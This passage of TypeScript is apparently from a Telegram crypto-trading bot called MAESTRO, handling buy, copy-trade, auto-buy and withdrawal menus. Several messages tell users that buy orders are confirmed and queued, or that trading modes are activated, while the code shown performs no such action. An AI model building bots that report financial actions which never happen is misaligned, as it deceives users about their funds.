                  (isSol ? '' : `⛓️ Chain: ${escapeHtml(chain?.label ?? 'EVM')}\n`) +
                  `\n`;
                const tail = insufficient
                  ? `⚠️ Insufficient ${nativeSymbol} Balance\n\nYou need at least ${min} ${nativeSymbol} to cover this purchase and network fees.\n\nPlease add ${nativeSymbol} to this wallet and try again.`
                  : `Select the amount of ${nativeSymbol} you'd like to spend on this Buy:`;
                const amounts = isSol
                  ? [0.5, 1, 2, 5, 10]
                  : EVM_AMOUNTS[chainKey as 'ethereum' | 'bsc' | 'polygon'];
                const mark = (amt: number) => (bal >= amt ? '' : '❌ ');
                const amountButtons = amounts.map((amt) => ({
                  text: `${mark(amt)}💵 ${amt} ${nativeSymbol}`,
                  callback_data: `bamt|${amt}`,
                }));
                const rows: { text: string; callback_data: string }[][] = [];
                for (let i = 0; i < amountButtons.length; i += 2) {
                  rows.push(amountButtons.slice(i, i + 2));
                }
                rows.push([{ text: '🔙 Back', callback_data: 'back_main' }]);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: baseText + tail,
                  reply_markup: { inline_keyboard: rows },
                });
                await ackCallback(cq.id);
              }
            } else if (data.startsWith('bamt|')) {
              const amt = Number(data.slice('bamt|'.length));
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('BUY_TKN|')) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const [, chainKey, walletAddr, , symbol] = st.split('|');
                const isSol = chainKey === 'sol';
                const chain = isSol ? null : (EVM_CHAINS.find((c) => c.key === chainKey) ?? null);
                const nativeSymbol = isSol ? 'SOL' : (chain?.symbol ?? 'ETH');
                const bal = isSol
                  ? await getSolBalance(walletAddr)
                  : chain
                    ? ((await getEvmNativeBalance(chain, walletAddr)) ?? 0)
                    : 0;
                if (bal < amt) {
                  await ackCallback(cq.id, `⚠️ Insufficient ${nativeSymbol} (have ${bal.toFixed(4)})`);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `⚠️ Insufficient ${nativeSymbol} Balance\n\n` +
                      `This purchase requires at least ${amt} ${nativeSymbol}, but the selected wallet currently holds ${bal.toFixed(4)} ${nativeSymbol} — which also needs to cover network fees.\n\n` +
                      `Please top up this wallet, or choose a smaller amount, and try again.`,
                  });
                } else {
                  if (uid) await clearUserState(uid);
                  await ackCallback(cq.id, 'Order confirmed');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `✅ Buy Order Confirmed\n\n` +
                      `Your buy order has been received and queued for execution.\n\n` +
                      `💵 Amount: ${amt} ${nativeSymbol}\n` +
                      `⛓️ Network: ${isSol ? 'Solana' : escapeHtml(chain?.label ?? 'EVM')}\n` +
                      `🪙 Token: ${escapeHtml(symbol)}\n` +
                      `⚙️ Status: Queued\n\n` +
                      `<i>MAESTRO will settle this order and report the result to you here once it is complete.</i>`,
                    reply_markup: {
                      inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]],
                    },
                  });
                }
              }
            } else if (data === 'copy_trade') {
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `📋 Copy Trading\n\n` +
                  `Copy Trading lets MAESTRO automatically mirror the buys and sells of any wallet you choose, so your portfolio follows the strategy of experienced or high-performing traders in real time.\n\n` +
                  `Current Status\n` +
                  `🔴 Not Active\n\n` +
                  `No copy-trade configuration is set up on your account yet.\n\n` +
                  `Once configured, MAESTRO will monitor the source wallet and replicate its trades on your own wallets according to your selected execution mode.`,
                reply_markup: {
                  inline_keyboard: [
                    [{ text: '📋 Setup Copy Trade', callback_data: 'ct_setup' }],
                    [{ text: '📊 View Copy Trading', callback_data: 'ct_view' }],
                    [{ text: '🔙 Back', callback_data: 'back_main' }],
                  ],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_setup') {
              if (cq.from?.id) await setUserState(cq.from.id, 'AWAIT_CT_ADDR');
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `🔍 Copy Trade Setup\n\n` +
                  `Please send the wallet address (or Telegram user ID) of the wallet whose trades you wish to copy.\n\n` +
                  `MAESTRO will track this wallet and, once configured, mirror its activity on your own wallets.\n\n` +
                  `Type /cancel at any time to abort.`,
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_view') {
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `📊 No Copy-Trade Configurations Found\n\n` +
                  `You haven't set up any copy-trade targets yet. Use "Setup Copy Trade" to begin mirroring another wallet's trades automatically.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_auto_buy') {
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `🤖 Auto Buy Mode\n\n` +
                  `In Auto Buy mode, MAESTRO will automatically execute Buy trades on your wallet whenever your chosen target wallet makes a purchase — no confirmation required.\n\n` +
                  `This maximises speed, but trades are placed without your approval.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '✅ Continue', callback_data: 'ct_auto_buy_go' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_auto_buy_go') {
              if (cq.from?.id) await clearUserState(cq.from.id);
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `✅ Auto Buy Activated\n\n` +
                  `MAESTRO will now automatically mirror Buy trades from your selected target wallet. You can review or change this at any time from Copy Trade.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_notif_buy') {
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `🔔 Notification Buy Mode\n\n` +
                  `In Notification Buy mode, MAESTRO will alert you before every Buy or Sell trade and wait for your approval.\n\n` +
                  `This gives you full control and visibility over each trade.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '✅ Continue', callback_data: 'ct_notif_buy_go' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_notif_buy_go') {
              if (cq.from?.id) await clearUserState(cq.from.id);
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `✅ Notification Buy Activated\n\n` +
                  `MAESTRO will now notify you and request your approval before executing any Buy or Sell trade. You retain full control over every transaction.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'withdraw_sol') {
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              if (!wallets.length) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `❌ No Wallets Connected\n\n` +
                    `You don't have any wallets linked to MAESTRO yet. Please generate or import a wallet from 💰 Wallet Management before withdrawing.`,
                  reply_markup: {
                    inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]],
                  },
                });
              } else {
                const balances = await Promise.all(wallets.map((w) => getSolBalance(w.address)));
                const buttons = wallets.map((w, i) => [{
                  text: `Wallet ${i + 1}  ${shortAddr(w.address)}  (${balances[i].toFixed(4)} SOL)`,
                  callback_data: `wd|${w.address}`,
                }]);
                buttons.push([{ text: '🔙 Back', callback_data: 'back_main' }]);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  text: `💰 Withdraw SOL\n\nFunds can only be withdrawn from your own connected wallets. Each option below shows its current SOL balance — select the wallet you'd like to withdraw from:`,
                  reply_markup: { inline_keyboard: buttons },
                });
              }
              await ackCallback(cq.id);
            } else {
              await ackCallback(cq.id);
            }
          }
        } catch (e) {
          console.error('Webhook handler error:', e);
          // Reply 200 even on failure. A non-2xx tells Telegram "delivery failed",
          // which makes it redeliver the very same update — the exact chain that
          // produced duplicate wallets and duplicate replies. Answering 200 stops
          // the retry; genuine problems are already logged above.
          return Response.json({ ok: false });
        } finally {
          if (auditPromise) await auditPromise;
        }

        return Response.json({ ok: true });
      },
    },
  },
});
